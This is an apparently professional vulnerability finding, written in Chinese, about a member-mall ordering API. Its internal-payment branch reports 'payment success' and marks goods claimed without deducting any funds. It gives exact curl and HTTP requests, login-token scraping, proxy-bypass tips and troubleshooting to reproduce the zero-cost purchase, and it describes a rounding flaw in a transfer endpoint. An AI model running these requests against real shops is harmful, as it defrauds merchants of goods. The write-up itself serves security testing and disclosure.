# 建单接口内部支付分支零扣款直接返回「支付成功」（业务逻辑 / 订单状态机缺陷）

## 一、结论一句话

`POST /mobile/order/cretaorder` 按 `paytype` 分支时，内部支付分支（`paytype=4`）在**完全没有任何扣款、没有产生任何订单流水**的情况下直接返回 `{"code":true,"msg":"支付成功"}`，同时把商品状态真实推进为「已领取」。第三方支付分支（`paytype=1`）则正常回「无法取得可用的支付通道」，两档形成明确对照。

## 二、前置条件

1. 一个**自建普通会员**会话：`Cookie: token=<HS256 JWT>`（`sub` = 自身 uid）。本例经 `POST /signin` 取得：
   - 先 `GET /signin` 抠一次性 `<input name="__token__" value=...>`，与登录 POST 复用同一 `PHPSESSID`；
   - `POST /signin`，`Content-Type: application/x-www-form-urlencoded`，头带 `X-Requested-With: XMLHttpRequest`，body `mobile=<手机号>&password=<口令>&__token__=<一次性>` → `{"code":200,"msg":"登陆成功"}`。
2. 一个**当前可被「领取」**的有价商品 id（从 `/mobile/goods/index` 的 `data-id` / `data-posturl` 取，不要猜）。
3. 信道：直连源站（`curl -sk --noproxy '*'` / `requests trust_env=False`），串行 ≥1.3s。走录制/改写型代理会让响应同形 → 全阴性假结论。

## 三、复现步骤（四步，缺一步都不能定性）

### 步骤 0 · 基线三件套（写操作之前先全部记录）

```bash
H='https://<target>'; T='<JWT>'
# a) 商品页：记下目标商品的「领取」按钮与全页「已领取」出现次数
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/goods/index" -o goods_before.html
#    期望：目标 id 含 <div class="btn btnclick" data-url="..." data-id="<ID>" data-posturl="/mobile/jspost/goods">领取</div>
#         全页「已领取」出现 0 次
# b) 钱包：逐类读取，不要只看汇总
for t in 1 2 3 4 5 6 7 8; do
  curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/wallet/balancelist/type/$t"
done
# c) 订单：确认基线为空
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/order/index"
```

### 步骤 1 · 主请求（内部支付分支）

```http
POST /mobile/order/cretaorder HTTP/1.1
Host: <target>
Cookie: token=<JWT>
X-Requested-With: XMLHttpRequest
Referer: https://<target>/mobile/buymember/onbuylevel/typename/5/id/<ID>
Content-Type: application/x-www-form-urlencoded

paytype=4&payid=0&id=<ID>&typename=5&num=1&price=0.01
```

实测回显：

```
HTTP 200 / 66B
{"code":true,"msg":"支付成功","url":"/mobile/member/index"}
```

> 注意 `price=0.01` 与服务端实际记账口径无关：客户端 `price` 在任何分支都不被采信（`price=0.01` 与 `price=300` 得到的 `native.amount` 相同，均按库价）。这一步命中不是「任意改价」，而是「该分支未产生扣款」。

### 步骤 2 · 回读差分（证明不是空响应 / 假成功）

```bash
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/goods/index" -o goods_after.html
# 判据：目标 id 的「领取」按钮消失；全页「已领取」+1；同类其它商品按钮仍在（差分只落在该商品）
for t in 1 2 3 4 5 6 7 8; do
  curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/wallet/balancelist/type/$t"
done
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/order/index"
# 判据：八个钱包逐类零变动；订单列表仍「暂无更多订单信息」（无订单流水）
sleep 20 && <重复上述三条>   # 排除延迟扣款
```

### 步骤 3 · 对照（排除「该接口对所有支付方式都直接成功」）

```http
POST /mobile/order/cretaorder
paytype=1&payid=0&id=<ID>&typename=5&num=1&price=1
```

实测回显：

```
HTTP 200 / 541B
{"code":false,"msg":"支付繁忙，请稍后再试",
 "moremsg":{"retCode":"9999","retMsg":"无法取得可用的支付通道[productId=8888,mchId=20000128]"},
 "native":{"amount":<库价>}}
```

⇒ 第三方分支走真实通道选择并失败，内部分支才零成本成功。

## 四、判据速查

| 观察 | 结论 |
|---|---|
| 建单回 `code:true`「支付成功」 + 商品「领取」消失/「已领取」+1 | 业务状态真实变更（不是空响应） |
| 八个钱包逐类零变动 + 订单列表仍空 + 20s 复查仍无变动 | 零扣款成立（无延迟扣款） |
| 同参数换 `paytype=1` 回「支付繁忙 / 无法取得可用的支付通道」 | 缺陷限于内部支付分支，不是全局放行 |
| 同参数打更高价商品回「余额不足，请及时充值。」 | 缺陷未泛化到任意商品，影响面 = 该商品 |
| 客户端 `price` 改了但 `native.amount` 不变 | 不是任意改价，别按改价定级 |

## 五、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 商品页没有「领取」按钮，或「已领取」已 ≥1 | 该商品已被领走 / 库存为 0，换一个可领商品 |
| `{"code":false,"msg":"余额不足，请及时充值。"}` | 命中商品单价高于账户余额（本例仅 2 元档商品成立），换低价商品或换实现路径 |
| `paytype` 猜错导致落到第三方分支 | `paytype` 枚举从商品页 `data-*` 或 `/mobile/buymember/onbuylevel` 页面的隐藏域里取真实值 |
| 只看响应体就写「零成本成交」 | 必须做步骤 2 的回读差分；同类站常见「假成功」（返回 ok 但不落库） |
| 走 mitm/录制代理后响应同形 | 一律 `--noproxy '*'` / `trust_env=False` 直连 |

## 六、相邻观察（同一 finding 摘要记载，未在本条的结构化证据里重放）

同一站点的股权/额度转账接口 `POST /mobile/stock/transfer` 接受小数金额且两端取整不对称：发送方按 `ceil(amount)` 扣减、接收方按 `floor(amount)` 入账（摘要记载 0.4 → 扣 1 / 收 0；1.9 → 扣 2 / 收 1；2.9 → 扣 3 / 收 2），零头在系统内被销毁。这类「同一笔金额在两处用不同舍入方向」是账务一致性缺陷的通用判据：**发送侧与接收侧分别记一次余额，用 0.1 粒度的小数做单变量差分**即可复现。复用时按本条同样的「基线 → 单发 → 回读 → 对照」四步执行，不要只信响应文案。

## 七、影响与定级

1. 缺陷本体：建单接口的内部支付分支缺少「金额计算 + 最小金额/正数校验 + 扣款与订单落库」三件套，直接返回业务成功并推进商品状态。
2. 实际危害：可重复触发零成本成交（本例商品价值 2 元，影响金额小），并可用于批量领走同类低价商品。
3. 定 medium 未定 high/critical：仅在单一低价商品上成立，未取得任意商品价格篡改或大额成交；但要按「状态机缺陷」记，因为它证明该分支**没有记账**而非只是回显错误。
4. 附带面：该建单链路前端无 `__token__`、无二次确认（`data-confirm="0"`），可被跨站直接提交（CSRF 面），但因缺陷本身不产生扣款，CSRF 的危害不叠加。

## 八、证伪条件

- 若对同一商品用 `paytype=4` 重复下单后，任一钱包出现 ≥0.01 的扣减，或其 `balancelist` 出现对应流水 ⇒ 零扣款不成立。
- 若该商品「领取」按钮未消失 ⇒ 业务未真实生效，本结论降级为「前端假成功」。
- 若同参数 `paytype=1` 也回「支付成功」 ⇒ 是全局放行，不是分支缺陷，需重新定级。

## 九、检索词

cretaorder、paytype、内部支付、支付成功、零扣款、钱包余额、balancelist、订单状态机、零成本成交、业务逻辑、金额校验、CSRF、会员商城、ThinkPHP